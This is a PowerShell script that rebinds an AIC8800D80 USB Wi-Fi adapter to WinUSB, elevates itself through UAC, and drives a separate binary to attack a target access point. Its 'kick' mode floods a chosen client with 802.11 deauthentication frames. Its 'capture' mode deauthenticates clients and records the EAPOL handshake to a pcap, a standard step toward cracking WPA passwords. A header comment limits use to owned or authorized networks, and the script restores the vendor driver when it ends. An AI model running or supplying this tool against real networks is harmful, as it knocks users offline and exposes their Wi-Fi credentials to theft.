# aic_deauth.ps1 — E0-32. Deauth AIC8800D80 por WinUSB con rebind reversible.
# Auto-eleva (UAC). Log absoluto. Restaura siempre vendor aicusbwifi/oem410.inf.
# SIN FIRMWARE(8). Solo redes propias/autorizadas.
param(
    [Parameter(Mandatory=$true)] [string]$Bssid,
    [Parameter(Mandatory=$true)] [int]$Freq,
    [string]$Client = '',
    [int]$FloodSecs = 10,
    [int]$Reason = 1,
    [int]$TailSecs = 10,
    [int]$Count = 5,
    [string]$Pcap = '',
    [string]$Mode = 'kick',
    [string]$InstanceId = 'USB\VID_A69C&PID_8D83\20220103',
    [string]$VendorService = 'aicusbwifi',
    [string]$VendorInf = 'oem410.inf',
    [string]$LogPath = 'C:\Users\Public\aic_deauth_app.log',
    [string]$ResultPath = 'C:\Users\Public\aic_deauth_app.result',
    [string]$UsbInf = '',
    [string]$VendorInfPath = '',
    [string]$Exe = ''
)

$ErrorActionPreference = 'Stop'

function Log([string]$m) { "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff') $m" | Out-File $LogPath -Append -Encoding utf8 }

# ---- re-elevacion UAC (padre no-admin vuelve sin stdout) ----
$principal = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    $argList = @('-NoProfile','-ExecutionPolicy','Bypass','-File',"`"$PSCommandPath`"")
    foreach ($k in $PSBoundParameters.Keys) {
        $v = $PSBoundParameters[$k]
        $argList += @("-$k", "`"$v`"")
    }
    $p = Start-Process powershell -ArgumentList $argList -Verb RunAs -Wait -PassThru
    exit $p.ExitCode
}

# ---- resolver rutas (sin hardcode) ----
$scriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path
if (-not $Exe)        { $Exe = Join-Path $scriptDir 'target\release\aic_fw.exe' }
if (-not $UsbInf)     { $UsbInf = Join-Path $scriptDir 'aic_winusb_pkg\aic8800_winusb.inf' }
if (-not $VendorInfPath) { $VendorInfPath = Join-Path $env:windir "INF\$VendorInf" }

Set-Content $LogPath "=== AIC8800D80 aic_deauth E0-32 $Bssid/$Freq client=$Client ===" -Encoding utf8
Set-Content $ResultPath 'result=pending' -Encoding utf8

$usbCat = [System.IO.Path]::ChangeExtension($UsbInf, '.cat')

Add-Type -TypeDefinition @'
using System; using System.Runtime.InteropServices;
public static class AicDriverSwitch {
  [DllImport("newdev.dll", CharSet=CharSet.Unicode, SetLastError=true)]
  public static extern bool UpdateDriverForPlugAndPlayDevices(IntPtr hwndParent,string hardwareId,string fullInfPath,uint installFlags,out bool rebootRequired);
}
'@

function Get-Prop([string]$id,[string]$key) { (Get-PnpDeviceProperty -InstanceId $id -KeyName $key -ErrorAction SilentlyContinue).Data }
function Get-Binding { "$(Get-Prop $InstanceId 'DEVPKEY_Device_Service') / $(Get-Prop $InstanceId 'DEVPKEY_Device_DriverInfPath')" }

$switched = $false
$originalNoHalt = $env:AIC_NOHALT
$resultCode = 1

try {
    # preflight
    foreach ($p in @($UsbInf,$usbCat,$VendorInfPath,$Exe)) { if (-not (Test-Path $p)) { throw "Missing required file: $p" } }
    if (-not (Get-PnpDevice -InstanceId $InstanceId -PresentOnly -ErrorAction SilentlyContinue)) { throw "AIC8800D80 no presente: $InstanceId" }
    $curSvc = Get-Prop $InstanceId 'DEVPKEY_Device_Service'
    $curInf = Get-Prop $InstanceId 'DEVPKEY_Device_DriverInfPath'
    Log "Initial binding: $curSvc / $curInf"
    if ($curSvc -notmatch $VendorService -or $curInf -ne $VendorInf) { throw "Binding vendor inesperado; rechazo rebind: $(Get-Binding)" }

    # stage WinUSB package
    & pnputil /add-driver $UsbInf 2>&1 | ForEach-Object { Log "$_" }
    if ($LASTEXITCODE -ne 0) { throw "staging WinUSB fallo $LASTEXITCODE" }

    $reboot=$false
    $ok=[AicDriverSwitch]::UpdateDriverForPlugAndPlayDevices([IntPtr]::Zero,'USB\VID_A69C&PID_8D83',$UsbInf,1,[ref]$reboot)
    if (-not $ok -or $reboot) { throw "rebind WinUSB fallo reboot=$reboot err=$([Runtime.InteropServices.Marshal]::GetLastWin32Error())" }
    $switched=$true

    $deadline=(Get-Date).AddSeconds(30)
    do {
        Start-Sleep -Milliseconds 500
        $svc=Get-Prop $InstanceId 'DEVPKEY_Device_Service'
    } while ($svc -notmatch 'WinUSB' -and (Get-Date) -lt $deadline)
    if ($svc -notmatch 'WinUSB') { throw "WinUSB no quedo bindeado: $svc" }
    Log "WinUSB bound: $svc"

    $env:AIC_NOHALT='1'
    if ($Mode -eq 'scan') {
        # read-only: escanea clientes, NO transmite (count=0)
        $scanSecs = [Math]::Max(1,$FloodSecs); $obs = [Math]::Max(1,$TailSecs)
        $args = @('aic_deauth_client', $Bssid, "$Freq", "$scanSecs", "0", "$obs")
    } elseif ($Mode -eq 'capture') {
        # D-13: deauth (count>0) + captura EAPOL a .pcap (arg 11).
        # Sin -Client: descubre el cliente del AP en el scan (universal).
        $scanSecs = [Math]::Max(1,$FloodSecs); $obs = [Math]::Max(1,$TailSecs)
        $args = @('aic_deauth_client', $Bssid, "$Freq", "$scanSecs", "$Count", "$obs", 'fixed', $Client, 'vifmac', "$Reason", $Pcap)
    } else {
        if (-not $Client) { throw "Mode kick requiere -Client MAC" }
        $args = @('aic_kick_flood', $Bssid, "$Freq", $Client, "$FloodSecs", "$Reason", "$TailSecs")
    }
    Log "running: aic_fw.exe $($args -join ' ')"
    $out = & $Exe @args 2>&1
    $out | ForEach-Object { Log "$_" }
    ($out | Out-String) | Out-File ($ResultPath + '.out') -Encoding utf8
    $resultCode = if ($LASTEXITCODE -eq 0) { 0 } else { 1 }
}
catch {
    $resultCode = 1
    Log "ERROR: $_"
}
finally {
    if ($null -eq $originalNoHalt) { Remove-Item Env:AIC_NOHALT -ErrorAction SilentlyContinue } else { $env:AIC_NOHALT = $originalNoHalt }
    if ($switched) {
        $restored=$false
        $deadline=(Get-Date).AddSeconds(45)
        do {
            $svc=Get-Prop $InstanceId 'DEVPKEY_Device_Service'
            $inf=Get-Prop $InstanceId 'DEVPKEY_Device_DriverInfPath'
            if ($svc -match $VendorService -and $inf -eq $VendorInf) { $restored=$true; break }
            if ($svc -notmatch $VendorService -or $inf -ne $VendorInf) {
                $reboot=$false
                [AicDriverSwitch]::UpdateDriverForPlugAndPlayDevices([IntPtr]::Zero,'USB\VID_A69C&PID_8D83',$VendorInfPath,1,[ref]$reboot) | Out-Null
            }
            Start-Sleep -Seconds 2
        } while ((Get-Date) -lt $deadline)
        if (-not $restored) {
            & pnputil /add-driver $VendorInfPath /install 2>&1 | ForEach-Object { Log "$_" }
            Start-Sleep -Seconds 5
            $svc=Get-Prop $InstanceId 'DEVPKEY_Device_Service'; $inf=Get-Prop $InstanceId 'DEVPKEY_Device_DriverInfPath'
            if ($svc -match $VendorService -and $inf -eq $VendorInf) { $restored=$true }
        }
        if (-not $restored) { $resultCode=2; Log "CRITICAL: vendor no restaurado: $(Get-Binding)" } else { Log "Vendor restored: $(Get-Binding)" }
    }
    Set-Content $ResultPath "result=$resultCode" -Encoding utf8
    Log "=== END result=$resultCode ==="
}

exit $resultCode
